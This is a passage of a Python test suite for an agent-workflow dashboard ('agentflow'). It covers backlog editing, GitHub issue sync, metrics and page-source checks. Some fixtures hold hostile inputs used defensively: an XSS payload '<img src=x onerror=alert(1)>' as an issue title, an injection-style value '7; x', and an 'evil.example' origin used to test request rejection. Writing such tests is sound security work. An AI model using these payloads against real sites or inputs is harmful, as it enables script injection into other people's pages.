    assert bdash.post("/api/backlog/start", {"module": "c"})[0] == 202
    settle(bdash)
    assert len(bdash.fake.calls) == 2 and "module:c" not in backlog_of(bdash)


@pytest.fixture
def kdash(flow_repo):
    """`bdash` over a pack whose work source is `backlog.yml`: `i` is an idea, `r` is ready, `z` is dropped."""
    flow_repo.configure({"work_source": {"kind": "backlog", "path": None}})
    (flow_repo.root / "backlog.yml").write_text(
        "version: 1\nitems:\n  - {id: i, title: An idea, status: backlog}\n"
        "  - {id: r, title: Ready one, status: ready}\n  - {id: z, title: Gone, status: dropped}\n", encoding="utf-8")
    run_git(flow_repo.root, "add", "-A")
    run_git(flow_repo.root, "commit", "-q", "-m", "backlog")
    spawn = FakeSpawn(flow_repo)
    server = make_server(flow_repo.root, flow_repo.cfg, "127.0.0.1", 0, TOKEN, spawn_run=spawn)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    dash = Dash(server, server.server_address[1], flow_repo, [])
    dash.fake = spawn
    yield dash
    server.close()
    thread.join(timeout=5)


def test_the_board_carries_a_backlog_files_items_dropped_list_and_note(kdash):
    data = payload(kdash.get("/api/board")[2])
    cards = {c["key"]: c for c in data["backlog"]}
    assert (cards["module:i"]["planning"], cards["module:i"]["label"]) == ("backlog", "An idea")
    assert data["backlog_dropped"] == [{"id": "z", "title": "Gone"}] and data["backlog_note"] == ""
    assert data["work_source_kind"] == "backlog"
    (kdash.flow.root / "backlog.yml").write_text("version: 1\nitems: [", encoding="utf-8")  # half written
    data = payload(kdash.get("/api/board")[2])
    assert data["backlog"] == [] and data["backlog_note"].startswith("backlog file ")


BLOCK_YML = ("version: 1\nitems:\n  - id: i\n    title: An idea\n    status: backlog\n"
             "  - id: r\n    title: Ready one\n    status: ready\n")


def _block_file(kdash) -> str:
    """`kdash`'s file rewritten in block style and committed; the page's sha of it."""
    (kdash.flow.root / "backlog.yml").write_text(BLOCK_YML, encoding="utf-8")
    run_git(kdash.flow.root, "add", "backlog.yml")
    run_git(kdash.flow.root, "commit", "-q", "-m", "block style")
    return payload(kdash.get("/api/board")[2])["backlog_sha256"]


def test_the_file_endpoint_adds_edits_and_moves_in_the_work_tree_only(kdash):
    sha = _block_file(kdash)
    root = kdash.flow.root
    head = run_git(root, "rev-parse", "HEAD")
    shas = [sha]
    for body in ({"op": "add", "item": {"id": "n", "title": "New one", "status": "ready"}},
                 {"op": "edit", "id": "n", "fields": {"title": "Renamed", "depends_on": ["i"]}},
                 {"op": "move", "id": "n", "direction": "up"}):
        code, _, raw = kdash.post("/api/backlog/file", {**body, "sha256": shas[-1]})
        answer = payload(raw)
        assert (code, answer["ok"]) == (200, True) and answer["sha256"] not in shas
        shas.append(answer["sha256"])
    text = (root / "backlog.yml").read_text(encoding="utf-8")
    assert text == ("version: 1\nitems:\n  - id: i\n    title: An idea\n    status: backlog\n"
                    "  - id: n\n    depends_on: [i]\n    title: Renamed\n    status: ready\n"
                    "  - id: r\n    title: Ready one\n    status: ready\n")
    assert payload(kdash.get("/api/board")[2])["backlog_sha256"] == shas[-1]
    assert run_git(root, "status", "--porcelain").splitlines() == [" M backlog.yml"]
    assert run_git(root, "rev-parse", "HEAD") == head  # no commit
    card = backlog_of(kdash)["module:n"]
    assert card["item"]["title"] == "Renamed" and card["item"]["depends_on"] == ["i"]


def test_the_file_endpoint_answers_409_on_a_stale_sha_and_400_on_a_bad_key(kdash):
    sha = _block_file(kdash)
    root = kdash.flow.root
    (root / "backlog.yml").write_text(BLOCK_YML.replace("Ready one", "Ready, edited"), encoding="utf-8")
    before = (root / "backlog.yml").read_bytes()
    code, _, raw = kdash.post("/api/backlog/file", {"op": "edit", "sha256": sha, "id": "r", "fields": {"title": "X"}})
    assert code == 409 and payload(raw)["error"] == "backlog.yml changed on disk since the page read it: reload"
    assert (root / "backlog.yml").read_bytes() == before
    fresh = payload(kdash.get("/api/board")[2])["backlog_sha256"]
    for body in ({"op": "edit", "sha256": fresh, "id": "r", "fields": {"plan": "docs/plans/x.md"}},
                 {"op": "edit", "sha256": fresh, "id": "r", "fields": {"lane": "nope"}},
                 {"op": "edit", "sha256": fresh, "id": "nope", "fields": {"title": "X"}},
                 {"op": "move", "sha256": fresh, "id": "i", "direction": "up"},
                 {"op": "move", "sha256": fresh, "id": "r", "direction": "sideways"},
                 {"op": "rename", "sha256": fresh, "id": "r"},
                 {"op": "edit", "id": "r", "fields": {"title": "X"}},
                 {"op": "add", "sha256": fresh, "item": "x"},
                 {"op": "edit", "sha256": fresh, "id": "r", "fields": {"title": "X"}, "extra": 1}):
        code, _, raw = kdash.post("/api/backlog/file", body)
        assert code == 400, body
        assert payload(raw)["error"]
    assert (root / "backlog.yml").read_bytes() == before
    Run.create(kdash.flow.cfg, root, "feature", {"module": "r"})
    code, _, raw = kdash.post("/api/backlog/file", {"op": "edit", "sha256": fresh, "id": "r",
                                                    "fields": {"status": "done"}})
    assert code == 409 and "r has a live run" in payload(raw)["error"]
    assert (root / "backlog.yml").read_bytes() == before


def test_add_from_a_spec_derives_id_and_title(kdash):
    sha = _block_file(kdash)
    spec = kdash.flow.root / "docs" / "specs" / "x.md"
    spec.parent.mkdir(parents=True, exist_ok=True)
    spec.write_text("# The X module\n\nStatus: proposed\n", encoding="utf-8")
    code, _, raw = kdash.post("/api/backlog/file", {"op": "add", "sha256": sha,
                                                    "item": {"id": "", "title": "", "spec": "docs/specs/x.md",
                                                             "status": "backlog"}})
    assert code == 200, raw
    card = backlog_of(kdash)["module:x"]
    assert card["item"]["title"] == "The X module" and card["item"]["spec"] == "docs/specs/x.md"
    assert card["item"]["status"] == "backlog"


@pytest.fixture
def kidash(kdash, monkeypatch, tmp_path):
    """`kdash` (a `backlog` pack) with the fake `gh` on PATH, `issues.sync_label: agentflow` and issue #7 listed."""
    gh_bin = Path(__file__).parent / "bin"
    monkeypatch.setenv("PATH", f"{gh_bin}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.setenv("FAKE_GH_LOG", str(tmp_path / "gh.log"))
    issue = {"number": 7, "title": "Fix the thing", "labels": [{"name": "agentflow"}],
             "url": "https://github.com/example/repo/issues/7",
             "blockedBy": {"nodes": [], "totalCount": 0}, "blocking": {"nodes": [], "totalCount": 0}}
    monkeypatch.setenv("FAKE_GH_ISSUE_LIST", json.dumps([issue]))
    kdash.flow.configure({"work_source": {"kind": "backlog", "path": None}, "issues": {"sync_label": "agentflow"}})
    kdash.server.cfg = kdash.flow.cfg
    from agentflow.dashboard import refresh_once

    refresh_once(kdash.server)
    return kdash


def test_the_file_endpoint_add_issue_appends_a_synced_issue(kidash):
    root = kidash.flow.root
    data = payload(kidash.get("/api/board")[2])
    assert {c["key"]: c for c in data["backlog"]}["issue:7"]["addable"] is True
    head = run_git(root, "rev-parse", "HEAD")
    code, _, raw = kidash.post("/api/backlog/file", {"op": "add_issue", "number": "7", "sha256": data["backlog_sha256"]})
    answer = payload(raw)
    assert (code, answer["ok"]) == (200, True) and answer["sha256"] != data["backlog_sha256"]
    assert run_git(root, "rev-parse", "HEAD") == head and run_git(root, "status", "--porcelain").splitlines() == [" M backlog.yml"]
    cards = backlog_of(kidash)
    assert cards["module:issue-7"]["item"]["title"] == "Fix the thing" and "issue:7" not in cards
    code, _, raw = kidash.post("/api/backlog/file", {"op": "add_issue", "number": "7", "sha256": answer["sha256"]})
    assert code == 409 and "issue-7" in payload(raw)["error"]  # an item names it now


def test_the_file_endpoint_refuses_a_bad_add_issue(kidash):
    root = kidash.flow.root
    sha = payload(kidash.get("/api/board")[2])["backlog_sha256"]
    before = (root / "backlog.yml").read_bytes()
    code, _, raw = kidash.post("/api/backlog/file", {"op": "add_issue", "number": "7", "sha256": "0" * 64})
    assert code == 409 and "changed on disk" in payload(raw)["error"]
    for body in ({"op": "add_issue", "number": 7, "sha256": sha},
                 {"op": "add_issue", "number": "7", "sha256": sha, "title": "mine"},
                 {"op": "add_issue", "sha256": sha},
                 {"op": "add_issue", "number": "7"},
                 {"op": "add_issue", "number": "7; x", "sha256": sha}):
        code, _, raw = kidash.post("/api/backlog/file", body)
        assert code == 400 and payload(raw)["error"], body
    assert kidash.post("/api/backlog/file", {"op": "add_issue", "number": "99", "sha256": sha})[0] == 409  # not synced
    assert (root / "backlog.yml").read_bytes() == before


def test_add_issue_is_a_409_outside_a_backlog_pack(idash):
    assert idash.server.cfg.work_source.kind != "backlog"
    code, _, raw = idash.post("/api/backlog/file", {"op": "add_issue", "number": "12", "sha256": "0" * 64})
    assert code == 409 and "backlog" in payload(raw)["error"]


def test_the_file_endpoint_needs_the_token_and_our_origin(kdash):
    sha = _block_file(kdash)
    body = {"op": "add", "sha256": sha, "item": {"id": "n", "title": "New"}}
    assert kdash.post("/api/backlog/file", body, token=None)[0] == 403
    assert kdash.post("/api/backlog/file", body, headers={"Origin": "https://evil.example"})[0] == 403
    assert (kdash.flow.root / "backlog.yml").read_text(encoding="utf-8") == BLOCK_YML


def test_an_idea_starts_only_with_confirm_true(kdash):
    code, _, body = kdash.post("/api/backlog/start", {"module": "i"})
    assert code == 409 and "must be confirmed" in payload(body)["error"]
    assert kdash.post("/api/backlog/start", {"module": "i", "confirm": "yes"})[0] == 400
    assert kdash.post("/api/backlog/start", {"module": "r"})[0] == 202  # a ready item needs no confirm
    assert kdash.post("/api/backlog/start", {"module": "i", "confirm": True})[0] == 202
    settle(kdash)
    assert [c["params"] for c in kdash.fake.calls] == [{"module": "r"}, {"module": "i"}]


def test_start_needs_a_module_or_an_item(bdash):
    assert bdash.post("/api/backlog/start", {})[0] == 400
    assert bdash.post("/api/backlog/start", {"item": "card:zzzz"})[0] == 409
    assert bdash.post("/api/backlog/start", {"item": "run:x"})[0] == 400
    assert bdash.post("/api/backlog/start", {"module": "nope"})[0] == 409


def test_remove_drops_a_card_unless_another_runs_after_it(bdash):
    first = payload(bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "1"}})[2])
    second = payload(bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "2"}, "after": [first["key"]]})[2])
    code, _, body = bdash.post("/api/backlog/remove", {"item": first["key"]})
    assert code == 409 and "2" in payload(body)["error"]
    assert bdash.post("/api/backlog/remove", {"item": second["key"]})[0] == 200
    assert bdash.post("/api/backlog/remove", {"item": first["key"]})[0] == 200
    assert bdash.post("/api/backlog/remove", {"item": "module:a"})[0] == 409
    assert not [k for k in backlog_of(bdash) if k.startswith("card:")]


@pytest.mark.parametrize("path, body", [
    ("/api/backlog", {"lane": "bug", "fields": {"issue": "7"}}),
    ("/api/backlog/start", {"module": "c"}),
    ("/api/backlog/remove", {"item": "card:x"}),
])
def test_backlog_routes_need_the_token_and_our_origin(bdash, path, body):
    assert bdash.post(path, body, token=None)[0] == 403
    assert bdash.post(path, body, headers={"Origin": "https://evil.example"})[0] == 403
    assert bdash.post(path, body, headers={"Host": "evil.example"})[0] == 403
    assert bdash.fake.calls == [] and backlog_of(bdash).keys() == {"module:a", "module:b", "module:c"}


def test_backlog_bodies_must_be_json_objects(bdash):
    assert bdash.request("POST", "/api/backlog/start", body=b'{"module": "c"}', headers={"Content-Type": "text/plain"})[0] == 415
    assert bdash.request("POST", "/api/backlog/start", body=b"[1]")[0] == 400
    assert bdash.request("POST", "/api/backlog/other", body=b"{}")[0] == 404
    assert bdash.get("/api/backlog/start")[0] == 404  # GET does nothing here


def test_backlog_events_join_the_live_stream(bdash):
    conn = http.client.HTTPConnection("127.0.0.1", bdash.port, timeout=5)
    try:
        conn.request("GET", "/api/events", headers={"X-Agentflow-Token": TOKEN})
        response = conn.getresponse()
        assert response.fp.readline() == b": connected\n"
        assert bdash.post("/api/backlog", {"lane": "bug", "fields": {"issue": "9"}})[0] == 200
        deadline = time.monotonic() + 3.0
        seen = None
        while time.monotonic() < deadline and seen is None:
            line = response.fp.readline().decode("utf-8")
            if line.startswith("data: "):
                message = json.loads(line[len("data: "):])
                if message["event"]["type"] == "item_added":
                    seen = message
        assert seen is not None and seen["run_id"] == "backlog"
    finally:
        conn.close()


def test_the_server_settles_interrupted_starts_when_it_comes_up(bdash):
    from agentflow import backlog
    from agentflow.dashboard import prepare

    backlog.begin_start(bdash.flow.cfg, bdash.flow.root, "module:c")  # the dashboard died after recording this
    assert backlog_of(bdash)["module:c"]["status"] == "starting"
    prepare(bdash.server)
    card = backlog_of(bdash)["module:c"]
    assert "interrupted" in card["failure"] and card["status"] != "starting"
    assert bdash.fake.calls == []


def test_the_refresh_round_updates_the_cards_and_starts_nothing(bdash):
    from agentflow.dashboard import refresh_once

    refresh_once(bdash.server)
    assert (runs_root(bdash.flow.root) / "queue.json").is_file()
    assert bdash.fake.calls == []


def test_a_failing_refresh_round_does_not_stop_the_loop(bdash, monkeypatch, capsys):
    from agentflow import backlog
    from agentflow.dashboard import refresh_once

    monkeypatch.setattr(backlog, "refresh", lambda cfg, repo: (_ for _ in ()).throw(OSError("disk full")))
    refresh_once(bdash.server)
    assert "disk full" in capsys.readouterr().err


@pytest.fixture
def idash(bdash, monkeypatch, tmp_path):
    """`bdash` with the fake `gh` on PATH, `issues.sync_label: agentflow`, and two labelled issues listed."""
    gh_bin = Path(__file__).parent / "bin"
    monkeypatch.setenv("PATH", f"{gh_bin}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.setenv("FAKE_GH_LOG", str(tmp_path / "gh.log"))
    issues = [{"number": 12, "title": "<img src=x onerror=alert(1)>", "labels": [{"name": "agentflow"}, {"name": "bug"}],
               "url": "https://github.com/example/repo/issues/12",
                "blockedBy": {"nodes": [], "totalCount": 0}, "blocking": {"nodes": [], "totalCount": 0}},
              {"number": 14, "title": "Taken", "labels": [{"name": "agentflow"}, {"name": "agentflow:in-progress"}],
               "url": "https://github.com/example/repo/issues/14",
                "blockedBy": {"nodes": [], "totalCount": 0}, "blocking": {"nodes": [], "totalCount": 0}}]
    monkeypatch.setenv("FAKE_GH_ISSUE_LIST", json.dumps(issues))
    bdash.flow.configure({"issues": {"sync_label": "agentflow"}})
    bdash.server.cfg = bdash.flow.cfg
    from agentflow.dashboard import refresh_once

    refresh_once(bdash.server)
    return bdash


def test_the_board_carries_synced_issues_and_their_note(idash):
    data = payload(idash.get("/api/board")[2])
    cards = {c["key"]: c for c in data["backlog"]}
    assert cards["issue:12"]["label"] == "#12 · <img src=x onerror=alert(1)>"  # shown through textContent
    assert cards["issue:12"]["lane"] == "bug" and cards["issue:14"]["status"] == "taken"
    assert data["issues_note"] == ""


def test_a_synced_issue_starts_but_a_taken_or_bad_one_does_not_and_none_can_be_removed(idash):
    code, _, body = idash.post("/api/backlog/start", {"item": "issue:12"})
    assert code == 202, body
    settle(idash)
    assert idash.fake.calls[-1]["params"] == {"issue": "12"}
    code, _, body = idash.post("/api/backlog/start", {"item": "issue:14"})
    assert code == 409 and "in-progress label" in payload(body)["error"]
    assert idash.post("/api/backlog/start", {"item": "issue:abc"})[0] == 400
    code, _, body = idash.post("/api/backlog/remove", {"item": "issue:14"})
    assert code == 409 and "loses the 'agentflow' label" in payload(body)["error"]


@pytest.fixture
def ddash(bdash, monkeypatch, tmp_path):
    """`bdash` with the fake `gh` on PATH and two labelled issues: #12 is blocked by #14, which blocks #12."""
    gh_bin = Path(__file__).parent / "bin"
    monkeypatch.setenv("PATH", f"{gh_bin}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.setenv("FAKE_GH_LOG", str(tmp_path / "gh.log"))

    def node(number):
        return {"id": f"I_{number}", "number": number, "state": "OPEN", "title": "t",
                "url": f"https://github.com/example/repo/issues/{number}"}

    def refs(*nodes):
        return {"nodes": list(nodes), "totalCount": len(nodes)}

    issues = [{"number": 12, "title": "Blocked", "labels": [{"name": "agentflow"}],
               "url": "https://github.com/example/repo/issues/12", "blockedBy": refs(node(14)), "blocking": refs()},
              {"number": 14, "title": "Blocker", "labels": [{"name": "agentflow"}],
               "url": "https://github.com/example/repo/issues/14", "blockedBy": refs(), "blocking": refs(node(12))}]
    monkeypatch.setenv("FAKE_GH_ISSUE_LIST", json.dumps(issues))
    bdash.flow.configure({"issues": {"sync_label": "agentflow"}})
    bdash.server.cfg = bdash.flow.cfg
    from agentflow.dashboard import refresh_once

    refresh_once(bdash.server)
    return bdash


def test_the_board_carries_blockers_and_blocks(ddash):
    cards = {c["key"]: c for c in payload(ddash.get("/api/board")[2])["backlog"]}
    assert cards["issue:12"]["status"] == "blocked"
    assert cards["issue:12"]["blocked_by"][0]["text"] == "issue #14 (in Backlog)"
    assert cards["issue:14"]["blocks"] == [{"key": "issue:12", "label": "#12"}]


def test_starting_a_blocked_issue_is_a_409(ddash):
    code, _, body = ddash.post("/api/backlog/start", {"item": "issue:12"})
    assert code == 409 and "runs after issue #14" in payload(body)["error"]
    assert ddash.fake.calls == []


def test_the_page_renders_the_blocks_line():
    page = page_source()
    assert 'text: "Blocks: " + names(item.blocks)' in page


def test_a_pack_without_a_backlog_block_still_syncs_its_issues(idash, monkeypatch):
    from agentflow import backlog
    from agentflow.dashboard import refresh_once

    monkeypatch.setattr(backlog, "refresh", lambda cfg, repo: pytest.fail("no backlog block: no git refresh"))
    idash.flow.configure({"issues": {"sync_label": "agentflow"}, "dashboard": {"backlog": None}})
    idash.server.cfg = idash.flow.cfg
    monkeypatch.setenv("FAKE_GH_ISSUE_LIST", "[]")
    refresh_once(idash.server)
    assert backlog._load_state(idash.flow.root)["issues"] == []


def test_a_pack_without_a_backlog_block_still_syncs_its_alerts(idash, monkeypatch):
    from agentflow import backlog
    from agentflow.dashboard import refresh_once

    seen = []
    monkeypatch.setattr(backlog, "refresh", lambda cfg, repo: pytest.fail("no backlog block: no git refresh"))
    monkeypatch.setattr(backlog, "sync_alerts", lambda cfg, repo: seen.append(repo) or "")
    idash.flow.configure({"vuln": {"probe": "ok", "sync": True}, "dashboard": {"backlog": None}}, edit=add_vuln_lane)
    idash.server.cfg = idash.flow.cfg
    refresh_once(idash.server)
    assert seen == [idash.flow.root]


def test_the_page_names_no_lane_phase_or_path(bdash):
    """The page is framework code: lanes, phases and the form fields all come from the board data."""
    # the two tab lists and `PLAN_TAB` name the artifact tabs (`plan` is a tab id there, as `define`'s `spec` is); nothing else may
    source = "\n".join(line for line in page_source().splitlines() if "RUN_TABS = [" not in line and "ARTIFACT_KINDS = [" not in line
                        and "PLAN_TAB = " not in line)
    cfg = bdash.flow.cfg
    for word in [*cfg.lanes, "CAPABILITY-MAP", "docs/", "origin/", "flow/"]:
        assert not re.search(rf"(?<![A-Za-z-]){re.escape(word)}(?![A-Za-z-])", source), word
    # a phase word may appear in prose, but never as a string the script compares against
    for phase in cfg.phases:
        assert f'"{phase}"' not in source and f"'{phase}'" not in source, phase


def test_the_page_shows_one_workflow_with_no_lane_filter():
    source = page_source()
    for gone in ('id="lane"', "ui.lane", 'lane: ""', "All lanes", "inLane", '"?lane="', '"Lane · phase › step"'):
        assert gone not in source, gone
    for card in ("text: card.lane", "text: item.lane"):
        assert card not in source, card  # a card names its work, not its lane
    assert "Phase › step" in source and "text: r.place" in source


def test_a_workflow_step_is_badged_only_when_it_runs_for_one_kind_of_work():
    source = page_source()
    block = source[source.index("function onlyFor"):source.index("function renderWorkflow")]
    assert "step.lanes.length !== 1" in block  # a step for two lanes or more carries no badge
    assert 'workLabel(step.lanes[0]) + " only"' in block
    assert "parent" in block  # a nested step doesn't repeat the badge of the step around it


def test_a_step_with_no_skill_is_labelled_by_what_it_is():
    source = page_source()
    start = source.index("function stepSkills")
    block = source[start:source.index("\n}\n", start)]
    # only an agent step that opts out of TDD (the eval `change`) says so; a gate like `setup` calls no agent
    assert 'step.type === "agent" && !step.tdd' in block
    assert 'gate: "no agent"' in block and 'ci: "runner action"' in block
    assert '?? "no skill (no TDD for prompt text)"' not in block


def test_a_phase_heading_keeps_its_name_apart_from_its_approval():
    source = page_source()
    rule = next(line for line in source.splitlines() if line.startswith(".col h2 {"))
    assert "gap:" in rule and "flex-wrap: wrap" in rule  # a long approval note wraps, never runs into "PLAN"


def test_the_new_task_form_asks_the_kind_of_work_with_radios():
    source = page_source()
    block = source[source.index("function newTaskDialog"):source.index("function renderBoard")]
    assert "What kind of work?" in block and 'type: "radio"' in block and "workLabel(name)" in block
    assert "nt-lane" not in block
    assert "body = { lane: kind()" in block  # the API still takes `lane`
    assert 'el("fieldset"' in block and 'el("legend"' in block
    assert "fields.replaceChildren(...parts.filter(Boolean))" in block  # `replaceChildren` prints a null as "null"


def test_every_lane_label_is_shown_in_the_real_config():
    from agentflow.config import load_config

    cfg = load_config(PYTHON_CONFIG)
    labels = cfg.raw["dashboard"]["backlog"]["lane_labels"]
    assert sorted(labels) == sorted(cfg.lanes)


def test_the_page_wires_the_backlog_actions():
    source = page_source()
    for needle in ('"/api/backlog"', '"/api/backlog/start"', '"/api/backlog/remove"', "> New task</span>", "Stop after",
                   "Can run in parallel", "Runs after:", "Parallel with:", "Start", "Remove", "after_choices",
                   "new_task", "lane_phases", "sync_note", "first_phase", "issues_note", "Taken elsewhere",
                   "linkNode", "alerts_note", "alerts-note", "severityClass"):
        assert needle in source, needle
    allow = re.search(r"\^\(type\|value[^\n]*", source).group(0)
    for attribute in ("disabled", "maxlength", "multiple"):
        assert attribute in allow, attribute


def test_a_blocked_backlog_card_gets_no_start_button_or_drag_handle():
    source = page_source()
    block = source[source.index("function backlogNode"):source.index("function renderBoard")]
    assert 'const canStart = !parked && (item.status === "parallel" || item.status === "ready") && item.startable !== false' in block  # not parked by a switch, not blocked, not starting, in the module lane
    assert "draggable: canStart" in block and "if (canStart) buttons.push" in block and "if (canStart) dragFrom" in block


def test_a_message_raised_while_the_dialog_is_open_shows_inside_it():
    """`showModal()` puts the dialog in the top layer, above any z-index: a #toast there is hidden under it."""
    source = page_source()
    markup = source[source.index('<dialog id="dlg">'):source.index("</dialog>")]
    assert '<p id="dlg-msg" class="gate-bad" role="alert" hidden></p>' in markup
    assert markup.index('id="dlg-msg"') < markup.index('class="dlg-buttons"')  # under the fields, above OK
    css = source[:source.index("</style>")]
    assert re.search(r"#dlg-msg\s*\{[^}]*overflow-wrap:\s*anywhere", css)
    helpers = source[source.index("function clearDialogMessage()"):source.index("async function api(")]
    assert "function showDialogMessage(text)" in helpers and '$("dlg-msg")' in helpers
    assert "textContent = text" in helpers and "innerHTML" not in helpers
    toast = helpers[helpers.index("function toast(text)"):]
    # only the open dialog's own OK collects a message, unseen until it knows the outcome: a success is never red
    assert "if (dialogSaid !== null) { dialogSaid = text; return; }" in toast
    assert '$("dlg").open' not in toast  # an unrelated toast never lands in the dialog


def test_the_dialog_clears_its_message_and_floats_a_success_message_once_closed():
    source = page_source()
    block = source[source.index("function dialog(title"):source.index("function rejectDialog")]
    assert block.count("clearDialogMessage()") >= 2  # on open, and again before each OK
    assert block.index("clearDialogMessage()") < block.index("dlg.showModal()")
    ok = block[block.index('ok.addEventListener("click"'):block.index('cancel.addEventListener')]
    assert "clearDialogMessage()" in ok
    assert re.search(r'dialogSaid = "";[^}]*try \{ done = await onOk\(\); \} finally \{[^}]*dialogSaid = null;', ok)
    assert re.search(r"dlg\.close\(\);\s*if \(said\) toast\(said\)", ok)  # a success message floats after close
    assert "else if (said) showDialogMessage(said)" in ok  # a failure's message stays in the dialog


def test_a_submit_that_outlives_its_dialog_neither_closes_nor_writes_into_the_next():
    """OK, then Escape (or another dialog) before the answer: the late answer floats and closes nothing."""
    source = page_source()
    block = source[source.index("function dialog(title"):source.index("function rejectDialog")]
    assert "const run = ++dialogRun;" in block
    ok = block[block.index('ok.addEventListener("click"'):block.index('cancel.addEventListener')]
    late = "if (run !== dialogRun || !dlg.open) { if (said) toast(said); return; }"
    assert late in ok and ok.index(late) < ok.index("dlg.close()")


# --------------------------------------------------------------------------- time and cost


def finished_run(flow_repo, module: str = "crm") -> Run:
    run = flow_repo.new_run({"module": module})
    run.emit("phase_started", phase="plan")
    run.emit("agent_started", agent="claude", pid=11, model="opus", effort="high", step="plan/plan", role="plan")
    run.emit("agent_session", session_id="m-1", model="claude-opus-5-5", key="plan/plan", pid=11)
    run.emit("agent_exited", session_id="m-1", exit_code=0, cost=1.25, key="plan/plan")
    run.emit("gate_result", key="plan/plan", gate="floor", passed=True, skipped=False, duration_s=0.0)
    run.emit("run_finished")
    return run


def test_metrics_route_shows_this_months_runs_by_phase_and_model(dash):
    run = finished_run(dash.flow)
    status, _, body = dash.get("/api/metrics")
    data = payload(body)
    assert status == 200 and data["from"] == datetime.now().astimezone().date().replace(day=1).isoformat()
    (row,) = data["runs"]
    assert row["run_id"] == run.id and row["module"] == "crm" and row["metrics"]["cost_usd"] == 1.25
    (plan,) = row["metrics"]["phases"]
    assert plan["models"][0] | {"agent_s": 0} == {"agent": "claude", "model": "claude-opus-5-5", "effort": "high",
                                                  "sessions": 1, "agent_s": 0, "cost_usd": 1.25}
    assert data["totals"]["cost_usd"] == 1.25 and data["totals"]["models"][0]["model"] == "claude-opus-5-5·high"
    detail = payload(dash.get(f"/api/runs/{run.id}")[2])
    assert detail["metrics"]["phases"][0]["phase"] == "plan"


def test_metrics_route_filters_by_date_range_and_lane(dash):
    finished_run(dash.flow)
    assert payload(dash.get("/api/metrics?from=2000-01-01&to=2000-01-31")[2])["runs"] == []
    assert len(payload(dash.get("/api/metrics?all=1")[2])["runs"]) == 1
    today = datetime.now().astimezone().date().isoformat()
    assert len(payload(dash.get(f"/api/metrics?from={today}&to={today}")[2])["runs"]) == 1
    assert payload(dash.get("/api/metrics?lane=bug")[2])["runs"] == []
    assert dash.get("/api/metrics?lane=nope")[0] == 404
    assert dash.get("/api/metrics?from=yesterday")[0] == 400
    assert dash.get("/api/metrics?from=2026-11-05&to=2026-11-01")[0] == 400
    assert dash.get("/api/metrics", token=None)[0] == 403


def test_scorecard_api_needs_the_token_and_returns_the_view(dash):
    assert dash.get("/api/scorecard", token=None)[0] == 403
    assert dash.get("/api/scorecard", token="wrong")[0] == 403
    status, _, body = dash.get("/api/scorecard")
    data = payload(body)
    assert status == 200 and set(data) == {"baseline", "lanes", "revert_rate"}
    assert data["baseline"] is False and data["lanes"] == {} and isinstance(data["revert_rate"], dict)
    assert dash.get("/api/scorecard?lane=nope")[0] == 404
    assert dash.get("/api/scorecard?from=yesterday")[0] == 400


def test_api_scorecard_has_revert_rate(dash):
    run_git(dash.flow.root, "update-ref", "-d", f"refs/remotes/origin/{dash.flow.cfg.project.fork_from}")
    status, _, body = dash.get("/api/scorecard?lane=bug")
    data = payload(body)
    assert status == 200 and "ramp" not in data and list(data["revert_rate"]) == ["bug"]
    assert data["revert_rate"]["bug"]["verdict"] == "unknown"  # the repo has no origin/<fork_from> to read
    assert dash.get("/api/scorecard?lane=nope")[0] == 404
    assert dash.get("/api/scorecard?from=2026-11-05&to=2026-11-01")[0] == 400
    assert "ramp" not in payload(dash.get("/api/scorecard")[2])


def test_metrics_view_has_a_scorecard_section(dash):
    page = dash.get("/", token=None)[2].decode("utf-8")
    metrics = page[page.index('id="metrics-view"'):]
    assert 'id="scorecard"' in metrics


def test_the_scorecard_compares_with_runs_after_the_baseline_unless_the_range_is_custom(dash):
    page = page_source()
    scorecard = page[page.index('id="scorecard"'):]
    assert scorecard.index("Scorecard</h2>") < scorecard.index('<p id="sc-range" class="muted"></p>') < scorecard.index('id="sc-body"')
    query = page[page.index("function scorecardQuery()"):page.index("async function loadScorecard()")]
    assert 'metricsUi.range === "custom"' in query and "metricsQuery" not in query
    assert query.count('params.set("from"') == 1 and "custom && metricsUi.from" in query
    assert '"Runs after the baseline"' in query and '"Runs that ended "' in query
    assert '$("sc-range").textContent' in query and "innerHTML" not in query
    load = page[page.index("async function loadScorecard()"):]
    assert load[:400].count("scorecardQuery()") == 1 and "metricsQuery()" not in load[:400]


def test_old_runs_stay_in_metrics_and_on_the_board(flow_repo):
    from datetime import UTC, timedelta

    from agentflow.views import board, metrics_view

    run = finished_run(flow_repo)
    later = datetime.now(UTC) + timedelta(days=62)
    assert metrics_view(flow_repo.root, flow_repo.cfg, now=later)["runs"] == []  # not started this month
    assert [r["run_id"] for r in metrics_view(flow_repo.root, flow_repo.cfg, now=later, all_time=True)["runs"]] == [run.id]
    assert [c["run_id"] for c in board(flow_repo.root, flow_repo.cfg, now=later)["cards"]] == [run.id]
    card = board(flow_repo.root, flow_repo.cfg, now=later)["cards"][0]
    assert card["wall_s"] >= 0 and card["spend"] == 1.25


@pytest.fixture(autouse=True)
def _no_cached_board_figures():
    from agentflow import views

    views._DIGEST_CACHE.clear()
    yield
    views._DIGEST_CACHE.clear()


def _count_reads(monkeypatch, run):
    """The run's event-log reads by the board's own figures (other readers, such as `list_runs`, are not counted)."""
    from agentflow import views

    reads = []
    real = views._digest

    def digest(run_, today, events=None):
        reads.append(run_.events.path)
        return real(run_, today, events)

    monkeypatch.setattr(views, "_digest", digest)
    return reads


def test_the_board_computes_an_unchanged_runs_figures_once(dash, monkeypatch):
    from agentflow.views import board

    run = finished_run(dash.flow)
    reads = _count_reads(monkeypatch, run)
    board(dash.flow.root, dash.flow.cfg)
    board(dash.flow.root, dash.flow.cfg)
    assert reads.count(run.events.path) == 1
    run.emit("run_archived", by="me")
    board(dash.flow.root, dash.flow.cfg)
    assert reads.count(run.events.path) == 2  # a changed log is read again


def test_a_live_runs_cached_figures_expire(dash, monkeypatch):
    from datetime import UTC, timedelta

    from agentflow.views import board

    run = awaiting(dash.flow)
    run.emit("step_started", key="plan/plan")  # not ended: its metrics are live
    reads = _count_reads(monkeypatch, run)
    t0 = datetime.now(UTC)
    first = board(dash.flow.root, dash.flow.cfg, now=t0)
    assert first["cards"][0]["run_id"] == run.id
    board(dash.flow.root, dash.flow.cfg, now=t0 + timedelta(seconds=5))
    assert len(reads) == 1
